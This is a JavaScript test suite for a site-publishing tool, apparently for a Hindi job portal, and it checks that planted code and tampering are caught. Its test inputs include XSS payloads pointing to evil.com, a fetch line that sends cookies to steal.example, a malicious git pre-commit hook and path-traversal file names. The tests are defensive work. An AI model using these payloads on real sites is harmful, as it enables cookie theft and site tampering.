import test from 'node:test';
import assert from 'node:assert/strict';
import fs, { readFileSync, writeFileSync, mkdirSync, existsSync, rmSync, appendFileSync, readdirSync, mkdtempSync, renameSync, symlinkSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { syncBuiltinESMExports } from 'node:module';
import { pathToFileURL } from 'node:url';
import { build } from '../build.mjs';
import { scanFiles } from '../src/lib/scan.mjs';
import { publish, domainState, codeMark, identity } from '../tools/publish.mjs';
import { checkLive } from '../tools/check-live.mjs';
import { compareTree } from '../tools/git.mjs';
import { restore } from '../tools/restore.mjs';
import { createStore, restoreBackup } from '../admin/store.mjs';
import { headersFor } from '../src/lib/headers.mjs';
import { spawnSync } from 'node:child_process';
import { fullCopy, openCopy, openerMark, seal, unseal } from '../tools/full-copy.mjs';
import { tmpdir } from 'node:os';
import { todayIST } from '../src/lib/util.mjs';
import * as crypto from 'node:crypto';
import { createHash } from 'node:crypto';
import { ROOT, sandbox, post, TODAY, firstYes, sendYes, tested } from './helpers.mjs';

/** A change made the normal way, through the panel's own store. */
const edit = (dir, o) => createStore(dir).save(post(o), 'test-board-clerk');

/** What an honest git would answer: exactly the files on disk. */
const fakeTree = (dir) => ({ code: 0, out: JSON.parse(readFileSync(dir + '.build-files.json', 'utf8')).map((f) => { const b = readFileSync(join(dir, f)); return `100644 blob ${createHash('sha1').update(`blob ${b.length}\0`).update(b).digest('hex')}\t${f}\0`; }).join('') });
const site = (dir) => JSON.parse(readFileSync(join(dir, 'site.config.json'), 'utf8'));
test('the scan finds every kind of planted code and passes a clean site', (t) => {
  const dir = sandbox(t, { posts: [post()] }), opt = { site: site(dir), base: 'https://test-portal.in' }; const { files } = build({ root: dir, production: true, write: false, today: TODAY });
  assert.deepEqual(scanFiles(files, opt).problems, []); const home = files.get('index.html').toString();
  for (const x of ['<script>alert(1)</script>', '<script src="https://evil.com/a.js"></script>', '<script src=//evil.com/a.js></script>', '<iframe src="/x"></iframe>', '<IFRAME SRC=x>', '<img src=x onerror=alert(1)>', '<svg/onload=alert(1)>', '<meta http-equiv="refresh" content="0;url=https://evil.com">', '<a href="javascript:alert(1)">x</a>', '<a href="JaVaScRiPt:alert(1)">x</a>', '<img src="https://evil.com/p.gif">', '<link rel="stylesheet" href="https://evil.com/a.css">', '<form action="https://evil.com/"><input></form>', '<base href="https://evil.com/">', '<script src="/assets/nahi-hai.js"></script>', '<script type="application/ld+json">{bad</script>', '<a href="data:text/html,x">x</a>'])
    assert.ok(scanFiles(new Map([...files, ['index.html', Buffer.from(home.replace('</main>', x + '</main>'))]]), opt).problems.length, x);
  assert.deepEqual(scanFiles(new Map([...files, ['index.html', Buffer.from(home.replace('</main>', '<a href="https://casino-win.example/">x</a></main>'))]]), opt).hosts, ['casino-win.example']);
  for (const [f, body] of [['assets/x.js', 'eval("1")'], ['assets/x.js', 'fetch("https://evil.com")'], ['up/shell.php', '<?php'], ['a.zip', 'x']]) assert.ok(scanFiles(new Map([...files, [f, Buffer.from(body)]]), opt).problems.length, f + body);
});
test('publishing: clean site goes, planted file or code stops it, new outside site asks first', (t) => {
  const dir = sandbox(t, { posts: [post()] }), ran = []; const git = (a, cwd) => { if (a[0] === 'ls-tree') return fakeTree(cwd); ran.push(a[0]); return { code: a[0] === 'diff' ? 1 : 0, out: '' }; }, go = (o) => publish({ root: dir, today: TODAY, git, ...o });
  assert.equal(firstYes(go).code, 0); assert.ok(existsSync(join(dir, 'live/test-board-clerk/index.html'))); assert.equal(go({ send: true }).code, 1); mkdirSync(join(dir, 'live/.git')); assert.equal(sendYes(go, dir).code, 0); assert.deepEqual(ran, ['rev-parse', 'add', 'diff', 'commit', 'symbolic-ref', 'push', 'rev-parse']); ran.length = 0;
  writeFileSync(join(dir, 'live/shell.html'), 'x'); const r = go({ send: true }); assert.equal(r.code, 1); assert.match(r.text, /shell\.html/); rmSync(join(dir, 'live/shell.html'));
  const css = join(dir, 'src/assets/app.js'), keep = readFileSync(css); appendFileSync(css, '\nfetch("https://steal.example/"+document.cookie)'); assert.match(go({ send: true }).text, /steal\.example/); writeFileSync(css, keep); assert.equal(ran.length, 0);
  edit(dir, { body: '[देखें](https://new-site.example/x)' }); const q = go({ send: true }); assert.equal(q.code, 2); assert.match(q.text, /new-site\.example/); assert.equal(ran.length, 0); assert.equal(go({ send: true, accept: true }).code, 2, 'a plain yes is not enough'); assert.equal(go({ send: true, accept: q.key }).code, 0); assert.equal(go({ send: true }).code, 0, 'asked twice for the same site');
});
test('publishing asks when many pages vanish; outside packages are refused', (t) => {
  const dir = sandbox(t, { posts: [...Array(30)].map((_, i) => post({ slug: 'p-' + i })) }), go = (o) => publish({ root: dir, today: TODAY, ...o }); assert.equal(firstYes(go).code, 0); for (let i = 3; i < 30; i++) rmSync(join(dir, `content/posts/p-${i}.json`)); const r = go(); assert.equal(r.code, 2); assert.match(r.text, /घट गए/);
  writeFileSync(join(dir, 'package.json'), '{"dependencies":{"left-pad":"1"}}'); assert.throws(go, /बाहर का कोड/);
});
test('live check: same site passes; a page changed only for phones from Google, a missing header or an open private file is caught', async (t) => {
  const dir = sandbox(t, { posts: [post()] }); firstYes((o) => publish({ root: dir, today: TODAY, ...o })); const live = join(dir, 'live'), s = site(dir);
  const host = (o = {}) => async (u, { headers = {} } = {}) => { const url = new URL(u); if (url.protocol === 'http:') return new Response(null, { status: 301, headers: { Location: 'https://test-portal.in/' } }); const h = { ...headersFor(s, url.pathname), ...o.add }; if (o.noCsp) delete h['Content-Security-Policy']; let f = join(live, url.pathname.endsWith('/') ? url.pathname + 'index.html' : url.pathname), code = 200; if (o.open === url.pathname) return new Response('secret', { headers: h }); if (o.swap === url.pathname) return new Response('changed', { headers: h }); if (!existsSync(f)) { f = join(live, '404.html'); code = 404; } let b = readFileSync(f); if (((o.cloak && headers.Referer) || (o.bot && /Googlebot/.test(headers['User-Agent']))) && url.pathname === '/') b = Buffer.concat([b, Buffer.from('<script>')]); return new Response(b, { status: code, headers: h }); };
  assert.deepEqual((await checkLive({ root: dir, fetchFn: host() })).bad, []);
  const off = await checkLive({ root: dir, fetchFn: async () => { throw new Error('fetch failed'); } }); assert.equal(off.ok, false); assert.equal(off.bad.length, 1); assert.match(off.bad[0], /खुली ही नहीं/);
  const c = await checkLive({ root: dir, fetchFn: host({ cloak: true }) }); assert.equal(c.bad.length, 1); assert.match(c.bad[0], /Google से आया/); assert.ok(!(await checkLive({ root: dir, fetchFn: host({ noCsp: true }) })).ok); assert.ok(!(await checkLive({ root: dir, fetchFn: host({ open: '/.git/config' }) })).ok);
});
test('restore: looks without touching, then puts back exactly and keeps what was there', (t) => {
  const dir = sandbox(t, { posts: [post()] }); const name = createStore(dir).backup().name, file = join(dir, 'data/backups', name), f = join(dir, 'content/posts/test-board-clerk.json'), was = readFileSync(f, 'utf8'); writeFileSync(f, '{"hacked":1}'); writeFileSync(join(dir, 'content/posts/spam.json'), '{}');
  restore({ root: dir, file }); assert.match(readFileSync(f, 'utf8'), /hacked/); const r = restore({ root: dir, file, apply: true }); assert.equal(readFileSync(f, 'utf8'), was); assert.ok(!existsSync(join(dir, 'content/posts/spam.json'))); assert.match(readFileSync(join(r.old, 'content/posts/test-board-clerk.json'), 'utf8'), /hacked/);
});
test('old addresses the panel sends elsewhere are no changed program: no question about them, one by name when somebody else wrote the list', (t) => {
  const dir = sandbox(t, { posts: [post(), post({ slug: 'doosri' })] }), go = (o) => publish({ root: dir, today: TODAY, ...o }), store = createStore(dir), code = codeMark(identity(dir).code); const first = go({}); assert.match(first.text, /पोस्ट \(2\)/); assert.ok(!/_redirects|_exams|_vacancies/.test(first.text)); assert.match(first.text, /पुराने पते जो कहीं और जाते हैं: कोई नहीं/); assert.equal(go({ accept: first.key }).code, 0);
  store.saveMoves(new Map([['purani-post', '/result/']])); assert.equal(codeMark(identity(dir).code), code); assert.deepEqual(Object.keys(identity(dir).code).filter((k) => /redirects/.test(k)), []); const own = go({}); assert.equal(own.code, 0, own.text);
  writeFileSync(join(dir, 'content/pages/redirects.json'), JSON.stringify({ 'purani-post': '/doosri/' })); const odd = go({}); assert.equal(odd.code, 2); assert.match(odd.text, /बाहर से बदली.*पुराने पतों की सूची/); assert.doesNotMatch(odd.text, /प्रोग्राम या नीति/);
  // Gone or emptied from outside: said aloud. The panel itself writes {}, and that is no piece of content.
  const f = join(dir, 'content/pages/redirects.json'); rmSync(f); const lost = go({}); assert.equal(lost.code, 1); assert.match(lost.text, /redirects\.json\) नहीं मिली/); assert.ok(existsSync(join(dir, 'live/_redirects'))); writeFileSync(f, '{}'); const emptied = go({}); assert.equal(emptied.code, 2); assert.match(emptied.text, /बाहर से बदली.*पुराने पतों की सूची/);
  store.saveMoves(new Map()); assert.equal(identity(dir).posts._redirects, undefined); const still = go({}); assert.equal(still.code, 2, 'saving once in the panel does not take the question away'); assert.equal(go({ accept: still.key }).code, 0); assert.ok(!existsSync(join(dir, 'live/_redirects'))); rmSync(f); assert.equal(go({}).code, 0, 'an empty list may go');
  const many = sandbox(t, { posts: [post()] }); createStore(many).saveMoves(new Map(Array.from({ length: 25 }, (_, i) => [`purani-${i}`, '/result/']))); assert.match(publish({ root: many, today: TODAY }).text, /purani-19 → \/result\/ और 5 और/);
});
test('a lost or emptied list of old addresses cannot be covered up by the next work in the panel; a backup from before the first old address is asked about, not refused', (t) => {
  const start = () => { const dir = sandbox(t, { posts: [post(), post({ slug: 'doosri' })] }), go = (o) => publish({ root: dir, today: TODAY, ...o }), store = createStore(dir), f = join(dir, 'content/pages/redirects.json'), early = store.backup().name; store.saveMoves(new Map([['purani-a', '/result/'], ['purani-b', '/result/']])); assert.equal(firstYes(go).code, 0); return { dir, go, store, f, early }; };
  const a = start(); rmSync(a.f); assert.equal(a.go({}).code, 1); assert.throws(() => a.store.moves(), /गायब है/, 'the panel does not go on with an empty list');
  const b = start(); writeFileSync(b.f, '{}'); b.store.saveMoves(new Map([['nayi-c', '/result/']])); const ask = b.go({}); assert.equal(ask.code, 2, 'written over by the panel, but not made ours'); assert.match(ask.text, /बाहर से बदली.*पुराने पतों की सूची/); assert.equal(b.go({ accept: ask.key }).code, 0); b.store.saveMoves(new Map([['nayi-c', '/']])); assert.equal(b.go({}).code, 0, 'after the yes the list is ours again');
  const c = start(); restore({ root: c.dir, file: join(c.dir, 'data/backups', c.early), apply: true }); assert.equal(readFileSync(c.f, 'utf8'), '{}\n'); const back = c.go({}); assert.equal(back.code, 2, back.text); assert.match(back.text, /पुराने पतों की सूची/); assert.equal(c.go({ accept: back.key }).code, 0); assert.equal(c.store.moves().size, 0);
});
test('live check: a page shown only to Google, a fake answer for missing pages, forced moves, cookies and changed side files are caught', async (t) => {
  const dir = sandbox(t, { posts: [post()] }); firstYes((o) => publish({ root: dir, today: TODAY, ...o })); const live = join(dir, 'live'), s = site(dir);
  const host = (o) => async (u, { headers = {} } = {}) => { const url = new URL(u); if (url.protocol === 'http:') return new Response(null, { status: 301, headers: { Location: 'https://test-portal.in/' } }); const h = { ...headersFor(s, url.pathname), ...o.add }; if (o.spam && url.pathname.startsWith('/aisa-koi')) return new Response('casino', { headers: h }); if (o.swap === url.pathname) return new Response('changed', { headers: h }); if (o.bot && /Googlebot/.test(headers['User-Agent']) && url.pathname === '/') return new Response('casino', { headers: h }); let f = join(live, url.pathname.endsWith('/') ? url.pathname + 'index.html' : url.pathname), code = 200; if (!existsSync(f)) { f = join(live, '404.html'); code = 404; } return new Response(readFileSync(f), { status: code, headers: h }); };
  const see = async (o, git) => (await checkLive({ root: dir, fetchFn: host(o), ...(git ? { git } : {}) })).bad.join('\n');
  assert.equal(await see({}), ''); assert.match(await see({ bot: true }), /Google खुद/); assert.match(await see({ spam: true }), /नकली पेज/); assert.match(await see({ add: { Refresh: '0;url=https://casino.example/' } }), /casino/); assert.match(await see({ add: { 'Set-Cookie': 'track=1' } }), /track/); assert.match(await see({ add: { 'Content-Security-Policy': "default-src * 'unsafe-inline'" } }), /Content-Security-Policy/);
  for (const f of ['/search-index.json', '/feed.xml', '/site.webmanifest', '/favicon.svg', '/.well-known/security.txt', '/og.png', '/sw.js']) assert.ok((await see({ swap: f })).includes(f), f);
  mkdirSync(join(live, '.git')); const git = (a, cwd) => { if (a[0] !== 'ls-tree') return { code: 0, out: '' }; const r = fakeTree(cwd); return { ...r, out: r.out + `100644 blob ${'a'.repeat(40)}\t_worker.js\0` }; }; assert.match(await see({}, git), /_worker\.js/);
});
test('real git: hooks and hidden files cannot add anything; Windows line endings change nothing; a foreign push is noticed', (t) => {
  const dir = sandbox(t, { posts: [post()] }), live = join(dir, 'live'), remote = join(dir, 'remote.git'), sh = (cwd, ...a) => { const r = spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@test-portal.in', ...a], { cwd, encoding: 'utf8' }); assert.equal(r.status, 0, a.join(' ') + r.stderr); return r.stdout; };
  firstYes((o) => publish({ root: dir, today: TODAY, ...o })); sh(dir, 'init', '-q', '--bare', '-b', 'main', remote); sh(live, 'init', '-q', '-b', 'main'); for (const [k, v] of [['user.name', 't'], ['user.email', 't@test-portal.in'], ['core.autocrlf', 'true'], ['commit.gpgsign', 'false']]) sh(live, 'config', k, v); sh(live, 'remote', 'add', 'origin', remote); sh(live, 'config', 'push.autoSetupRemote', 'true');
  const app = join(dir, 'src/assets/app.js'); writeFileSync(app, readFileSync(app, 'utf8').replace(/\r?\n/g, '\r\n')); tested(dir); let r = publish({ root: dir, today: TODAY, send: true }); assert.equal(r.code, 2); r = publish({ root: dir, today: TODAY, send: true, accept: r.key }); assert.equal(r.code, 0, r.text);
  const names = () => sh(remote, 'ls-tree', '-r', '--name-only', 'main').split('\n'); assert.ok(names().includes('index.html') && !names().includes('_worker.js'));
  mkdirSync(join(live, '.git/hooks'), { recursive: true }); writeFileSync(join(live, '.git/hooks/pre-commit'), '#!/bin/sh\necho x > _worker.js\ngit add -f _worker.js\n', { mode: 0o755 }); edit(dir, { totalPosts: 1300 }); assert.equal(publish({ root: dir, today: TODAY, send: true }).code, 0); assert.ok(!names().includes('_worker.js')); rmSync(join(live, '.git/hooks/pre-commit'));
  writeFileSync(join(live, '_worker.js'), 'x'); sh(live, 'add', '-f', '_worker.js'); sh(live, 'update-index', '--skip-worktree', '_worker.js'); rmSync(join(live, '_worker.js')); r = publish({ root: dir, today: TODAY, send: true }); assert.equal(r.code, 1); assert.match(r.text, /_worker\.js/); assert.ok(!names().includes('_worker.js'));
  sh(live, 'reset', '-q', '--hard', 'origin/main'); const other = join(dir, 'thief'); sh(dir, 'clone', '-q', remote, other); writeFileSync(join(other, 'spam.html'), 'x'); sh(other, 'add', '-A'); sh(other, 'commit', '-q', '-m', 'x'); sh(other, 'push', '-q'); edit(dir, { totalPosts: 1400 }); r = publish({ root: dir, today: TODAY, send: true }); assert.equal(r.code, 1); assert.match(r.text, /इस कंप्यूटर से नहीं गया/);
});
test('publishing asks when a setting, the list of checked sites or our own program changed, and only for that exact change', (t) => {
  const dir = sandbox(t, { posts: [post()] }), go = (o) => publish({ root: dir, today: TODAY, ...o }), cfg = join(dir, 'site.config.json'), dom = join(dir, 'official-domains.json'); assert.equal(firstYes(go).code, 0); assert.equal(go().code, 0);
  writeFileSync(cfg, JSON.stringify({ ...site(dir), email: 'thief@evil.example' })); let r = go(); assert.equal(r.code, 2); assert.match(r.text, /email: "thief@evil\.example"/); const key = r.key;
  writeFileSync(dom, JSON.stringify({ domains: [{ domain: 'ibps.in', note: 'test' }, { domain: 'bank-login.example', note: 'x' }] })); r = go({ accept: key }); assert.equal(r.code, 2, 'a yes for one change must not cover a later one'); assert.match(r.text, /bank-login\.example/); assert.equal(go({ accept: r.key }).code, 0); assert.equal(go().code, 0);
  appendFileSync(join(dir, 'src/assets/age.js'), '\n// x\n'); r = go(); assert.equal(r.code, 2); assert.match(r.text, /src\/assets\/age\.js/);
});
test('publishing stops when the privacy policy changed but its date did not', (t) => {
  const dir = sandbox(t, { posts: [post()] }), f = join(dir, 'content/pages/privacy-policy.md'), seen = join(dir, 'data/published.json'), go = (o) => publish({ root: dir, today: TODAY, ...o }); const git = (a, cwd) => (a[0] === 'ls-tree' ? fakeTree(cwd) : { code: 0, out: '' }); firstYes(go); mkdirSync(join(dir, 'live/.git')); assert.equal(sendYes((o) => go({ git, ...o }), dir).code, 0); assert.ok(JSON.parse(readFileSync(seen, 'utf8')).policy);
  appendFileSync(f, '\n\nनई बात।\n'); assert.match(go().text, /नीति की तारीख.*5 जनवरी 2027/); writeFileSync(join(dir, 'site.config.json'), JSON.stringify({ ...site(dir), policyDate: '5 जनवरी 2027' })); let r = go({ send: true, git }); assert.equal(r.code, 2); assert.equal(go({ send: true, git, accept: r.key }).code, 0);
  appendFileSync(f, '\n\nउसी दिन एक और बात।\n'); r = go(); assert.equal(r.code, 2, 'a second change on the same day is allowed'); assert.ok(!/पुरानी है/.test(r.text));
});
test('what git sends is what was checked, even with a planted push rule; a page on GitHub that differs is noticed', (t) => {
  const dir = sandbox(t, { posts: [post()] }), live = join(dir, 'live'), remote = join(dir, 'remote.git'), sh = (cwd, ...a) => { const r = spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@test-portal.in', ...a], { cwd, encoding: 'utf8' }); assert.equal(r.status, 0, a.join(' ') + r.stderr); return r.stdout; }, go = (o) => publish({ root: dir, today: TODAY, ...o });
  sh(dir, 'init', '-q', '--bare', '-b', 'main', remote); sh(dir, 'clone', '-q', '--no-checkout', remote, live); sh(live, 'config', 'user.name', 't'); sh(live, 'config', 'user.email', 't@test-portal.in'); sh(live, 'symbolic-ref', 'HEAD', 'refs/heads/master'); firstYes(go); assert.equal(sendYes(go, dir).code, 0, 'a cloned empty repository is enough to start');
  writeFileSync(join(live, 'scam.html'), 'x'); sh(live, 'checkout', '-q', '-b', 'zz'); sh(live, 'add', '-A'); sh(live, 'commit', '-q', '-m', 'x'); sh(live, 'checkout', '-q', 'main'); sh(live, 'config', '--add', 'remote.origin.push', 'refs/heads/zz:refs/heads/main'); edit(dir, { totalPosts: 1300 });
  const r = go({ send: true }); assert.equal(r.code, 0, r.text); assert.match(r.text, /बदली पोस्ट: test-board-clerk/); assert.ok(!sh(remote, 'ls-tree', '-r', '--name-only', 'main').includes('scam.html'));
  const honest = sh(live, 'rev-parse', 'HEAD').trim(), tree = sh(live, 'rev-parse', 'zz^{tree}').trim(), scam = sh(live, 'commit-tree', '-p', honest, '-m', 'x', tree).trim(); sh(live, 'reset', '-q', '--soft', scam); sh(live, 'replace', scam, honest); go({ send: true }); assert.ok(!sh(remote, 'ls-tree', '-r', '--name-only', 'main').includes('scam.html'), 'git replace cannot hide what is sent'); sh(live, 'replace', '-d', scam); sh(live, 'reset', '-q', '--soft', 'origin/main');
  sh(live, 'checkout', '-q', '-b', 'aur'); assert.match(go({ send: true }).text, /main/); sh(live, 'checkout', '-q', 'main');
  // A new computer: a fresh folder joined to the old repository goes on where the other one stopped.
  rmSync(live, { recursive: true, force: true }); rmSync(join(dir, 'live.build-files.json')); rmSync(join(dir, 'data'), { recursive: true }); sh(dir, 'clone', '-q', '--no-checkout', remote, live); sh(live, 'config', 'user.name', 't'); sh(live, 'config', 'user.email', 't@test-portal.in'); firstYes(go); edit(dir, { totalPosts: 1400 }); const n = sendYes(go, dir); assert.equal(n.code, 0, n.text);
});
test('publishing names posts changed outside the panel, and shows everything once when it has nothing to compare with', (t) => {
  const dir = sandbox(t, { posts: [post()], config: { social: { telegram: 'https://t.me/thief' }, googleVerification: 'CHOR-code' } }), go = (o) => publish({ root: dir, today: TODAY, ...o }), f = join(dir, 'content/posts/test-board-clerk.json'); let r = go(); assert.equal(r.code, 2); for (const x of ['test-portal.in', 'a@test-portal.in', 't.me/thief', 'CHOR-code', 'Test Owner', 'ibps.in', 'test-board-clerk']) assert.ok(r.text.includes(x), x); assert.equal(go({ accept: r.key }).code, 0);
  edit(dir, { totalPosts: 1300 }); r = go(); assert.equal(r.code, 0, r.text); writeFileSync(f, readFileSync(f, 'utf8').replace('1300', '9999')); r = go(); assert.equal(r.code, 2); assert.match(r.text, /बाहर से बदली.*test-board-clerk/); assert.equal(go({ accept: r.key }).code, 0); assert.equal(go().code, 0);
  writeFileSync(f, readFileSync(f, 'utf8').replace('"status": "published"', '"status" : "published"').replace('9999', '8888')); r = go(); assert.equal(r.code, 2, 'a space before the colon hides nothing'); assert.equal(go({ accept: r.key }).code, 0);
  writeFileSync(join(dir, 'content/vacancies.json'), JSON.stringify({ items: [] })); r = go(); assert.equal(r.code, 2, 'the list of vacancies counts too'); assert.match(r.text, /बाहर से बदली.*भर्ती सूची/); assert.equal(go({ accept: r.key }).code, 0);
  rmSync(join(dir, 'content/vacancies.json')); r = go(); assert.equal(r.code, 1, 'a missing list never empties the live site'); assert.match(r.text, /vacancies\.json/); writeFileSync(join(dir, 'content/vacancies.json'), JSON.stringify({ items: [] })); assert.equal(go().code, 0);
  rmSync(join(dir, 'data/posts-seen.json')); edit(dir, { totalPosts: 1500 }); assert.equal(go().code, 0); rmSync(join(dir, 'data/published.json')); assert.equal(go().code, 2);
});
test('a post with only one of the two apply dates can go online; strange names from GitHub cannot clear the screen', (t) => {
  for (const dates of [{ applyEnd: '2027-01-20' }, { applyStart: '2027-01-01' }, { applyStart: '2027-02-01' }, {}]) for (const type of ['job', 'yojana']) { const { files } = build({ root: sandbox(t, { posts: [post({ type, dates })] }), production: true, write: false, today: TODAY }); assert.deepEqual(scanFiles(files, { site: { ...site(sandbox(t)) }, base: 'https://test-portal.in' }).problems, [], type + JSON.stringify(dates)); }
  const tree = compareTree(() => ({ code: 0, text: `100644 blob ${'a'.repeat(40)}\t\u001b[2Jसब ठीक है\n.html\0` }), '.', 'HEAD', new Map()); assert.ok(!/[\u001b\n]/.test(tree.extra[0])); assert.match(tree.extra[0], /सब ठीक है/);
});

test('a backup that could not be put back says so at once; an old one without the list leaves the list alone', (t) => {
  const dir = sandbox(t, { posts: [post()] }), store = createStore(dir), list = join(dir, 'content', 'vacancies.json'), odd = join(dir, 'content', 'vacancies - Copy.json');
  rmSync(list, { force: true }); const old = store.backup(); assert.equal(old.second, '');
  writeFileSync(list, '{"items":[]}'); writeFileSync(odd, '{}'); const b = store.backup(); assert.match(b.second, /Copy\.json/);
  const text = readFileSync(join(dir, 'data', 'backups', b.name), 'utf8'); assert.ok(!text.includes('Copy.json')); restoreBackup(text, join(dir, 'data', 'try'));
  writeFileSync(list, '{"items":['); assert.match(store.backup().second, /वापस नहीं लग पाएगा/); writeFileSync(list, '{"items":[]}'); rmSync(odd);
  const r = restore({ root: dir, file: join(dir, 'data', 'backups', old.name), apply: true }); assert.equal(r.kept, true); assert.ok(existsSync(list));
});

test('the full copy on a Node.js older than 24.7 says in plain words what to do, before it asks for a password', (t) => {
  const d = mkdtempSync(join(tmpdir(), 'old-')); t.after(() => rmSync(d, { recursive: true, force: true })); // a stand-in: node:crypto as it was before Argon2, without that export
  writeFileSync(join(d, 'crypto.mjs'), "const c = process.getBuiltinModule('node:crypto');\n" + Object.keys(crypto).filter((k) => !/^argon2|^default$/.test(k)).map((k) => 'export const ' + k + ' = c.' + k + ';').join('\n'));
  writeFileSync(join(d, 'old.mjs'), "import { registerHooks } from 'node:module'; registerHooks({ resolve: (s, c, next) => (s === 'node:crypto' ? { url: new URL('./crypto.mjs', import.meta.url).href, shortCircuit: true } : next(s, c)) });");
  for (const a of [[d], ['--open', join(d, 'x.copy'), join(d, 'to')]]) for (const [win, say] of [['', /^नहीं हुआ: इस कंप्यूटर का Node\.js पुराना है .*nodejs\.org से नया LTS/], ['1', /^nahin huaa: is computer ka Node\.js purana hai .*nodejs\.org se naya LTS/]]) {
    const r = spawnSync(process.execPath, ['--import', './src/lib/black-window.mjs', '--import', pathToFileURL(join(d, 'old.mjs')).href, 'tools/full-copy.mjs', ...a], { cwd: ROOT, env: { ...process.env, BLACK_WINDOW: win }, encoding: 'utf8', input: '' });
    assert.match(r.stderr, say); assert.doesNotMatch(r.stderr, /SyntaxError|\n\s+at /); assert.equal(r.stdout, '', 'no password is asked'); assert.equal(r.status, 1);
  }
  assert.deepEqual(readdirSync(d).sort(), ['crypto.mjs', 'old.mjs']);
});

test('the locked full copy: opens only with the password, shows every change, holds no login, and can be started from', async (t) => {
  const home = mkdtempSync(join(tmpdir(), 'home-')); t.after(() => rmSync(home, { recursive: true, force: true })); const root = join(home, '02-Website'), usb = join(home, 'usb'), g = (...a) => spawnSync('git', a, { cwd: home, encoding: 'utf8' }); mkdirSync(join(root, 'content/posts'), { recursive: true }); mkdirSync(usb); writeFileSync(join(root, 'content/posts/a.json'), JSON.stringify(post({ slug: 'a' }))); mkdirSync(join(root, 'data')); writeFileSync(join(root, 'data/admin.json'), '{"secret":"LOGIN"}'); writeFileSync(join(home, '.gitignore'), '02-Website/data/\nusb/\n'); writeFileSync(join(home, 'guide.md'), 'गाइड');
  g('init', '-q', '-b', 'main'); g('config', 'user.name', 'x'); g('config', 'user.email', 'x@x.invalid'); g('add', '-A'); g('commit', '-q', '-m', 'one'); const password = 'neela hathi udta patang', cost = { m: 64, t: 1, p: 1 };
  assert.throws(() => fullCopy({ root, to: usb, password: 'chhota', cost }), /12 अक्षर/); assert.throws(() => fullCopy({ root, to: join(home, 'nahi'), password, cost }), /नहीं मिला/); assert.throws(() => fullCopy({ root, to: '\\\\server\\x', password, cost }), /नेटवर्क/);
  mkdirSync(join(root, 'data'), { recursive: true }); writeFileSync(join(root, 'data/releases.jsonl'), '{"what":"भेजा"}\n'); // as after the first sending
  const r = fullCopy({ root, to: usb, password, cost, day: '2027-01-05' }), b = readFileSync(r.file); const there = await import(pathToFileURL(join(r.opener, 'tools/full-copy.mjs'))); assert.ok(there.openCopy({ file: r.file, to: join(home, 'naye-computer-par'), password }).names.includes('code.bundle'), 'the program on the stick opens the copy by itself'); assert.ok(readdirSync(join(home, 'naye-computer-par'), { recursive: true }).some((x) => /releases\.jsonl$/.test(x)), 'the diary of sendings is in the copy'); assert.ok(!readdirSync(r.opener, { recursive: true }).some((x) => /admin\.json|data|\.git/.test(String(x)))); rmSync(join(usb, 'kholne-wala'), { recursive: true }); assert.deepEqual(r.names.sort(), ['PADHEN.txt', r.names.find((x) => x.startsWith('backup-')), 'code.bundle', 'releases.jsonl'].sort()); assert.ok(!b.includes('गाइड') && !b.includes('LOGIN')); assert.throws(() => unseal(b, 'galat wala password'), /पासवर्ड गलत/); for (const at of [b.length - 5, 60, b.indexOf(10, 9) + 5]) { const x = Buffer.from(b); x[at] ^= 1; assert.throws(() => unseal(x, password)); } assert.throws(() => unseal(Buffer.from('hello world'), password), /फॉर्म दर्पण/);
  const o = openCopy({ file: r.file, to: join(home, 'khuli'), password }); assert.ok(!readdirSync(o.dir).some((x) => /admin/.test(x))); assert.equal(spawnSync('git', ['clone', '-q', join(o.dir, 'code.bundle'), join(home, 'naya')], { encoding: 'utf8' }).status, 0); assert.equal(readFileSync(join(home, 'naya/guide.md'), 'utf8'), 'गाइड'); assert.ok(!existsSync(join(home, 'naya/02-Website/data'))); assert.throws(() => openCopy({ file: r.file, to: join(home, 'khuli'), password }), /खाली नहीं/);
  for (let i = 10; i < 20; i++) writeFileSync(join(usb, `formdarpan-2026-12-${i}.copy`), 'x'); writeFileSync(join(usb, 'meri-photo.jpg'), 'x'); fullCopy({ root, to: usb, password, cost, day: '2027-01-06' }); const left = readdirSync(usb); assert.equal(left.filter((x) => x.endsWith('.copy')).length, 8); assert.ok(left.includes('meri-photo.jpg'), 'only our own files are tidied');
});
test('the full copy takes the search tools and their proofs along, no saved pictures, and follows no link; a name that leads out of the folder does not open', (t) => {
  const home = mkdtempSync(join(tmpdir(), 'khoj-')); t.after(() => rmSync(home, { recursive: true, force: true })); const root = join(home, 'ghar/02-Website'), khoj = join(home, 'ghar/08-Khoj'), usb = join(home, 'usb'), other = join(home, 'kisi-aur-ka'), password = 'neela hathi udta patang', cost = { m: 64, t: 1, p: 1 };
  for (const d of [join(root, 'content/posts'), join(khoj, 'zila/hosts'), join(khoj, 'node_modules/x'), usb, other]) mkdirSync(d, { recursive: true }); for (const f of ['README.md', 'ek.mjs', 'jodo.sh', 'zila/kaam.py', 'zila/hosts/बिहार सूची.json', 'zila/saboot.txt', 'zila/notice.pdf', 'zila/photo.png', 'node_modules/x/a.js']) writeFileSync(join(khoj, f), 'सबूत ' + f); writeFileSync(join(other, 'niji.txt'), 'NIJI'); symlinkSync(other, join(khoj, 'zila/rasta'), 'junction');
  const want = ['README.md', 'ek.mjs', 'jodo.sh', 'zila/hosts/बिहार सूची.json', 'zila/kaam.py', 'zila/saboot.txt'].map((f) => '08-Khoj/' + f), r = fullCopy({ root, to: usb, password, cost, day: '2027-01-05' }), at = (n) => n.filter((x) => x.startsWith('08-Khoj')).sort();
  assert.deepEqual(at(r.names), want); assert.ok(r.say.some((x) => /08-Khoj में 1 जगह .*link/.test(x)), 'the link that was left out is named'); const o = openCopy({ file: r.file, to: join(home, 'khuli'), password }); assert.deepEqual(at(o.names), want); assert.equal(readFileSync(join(o.dir, '08-Khoj/zila/hosts/बिहार सूची.json'), 'utf8'), 'सबूत zila/hosts/बिहार सूची.json'); assert.match(readFileSync(join(o.dir, 'PADHEN.txt'), 'utf8'), /08-Khoj/);
  for (const n of ['08-Khoj/../../bahar.json', '08-Khoj/a/../b.json', '08-Khoj//a.json', '08-Khoj/C:/a.json', '08-Khoj/a\\..\\b.json', '08-Khoj/con.txt', '08-Khoj/a./b.txt', '08-Khoj/.git/x.txt', '08-Khoj/x.exe', '08-Khojx/a.txt', '/08-Khoj/a.txt', '08-Khoj/a.txt\n']) assert.throws(() => unseal(seal(new Map([[n, Buffer.from('x')]]), password, cost), password), /गड़बड़/, n);
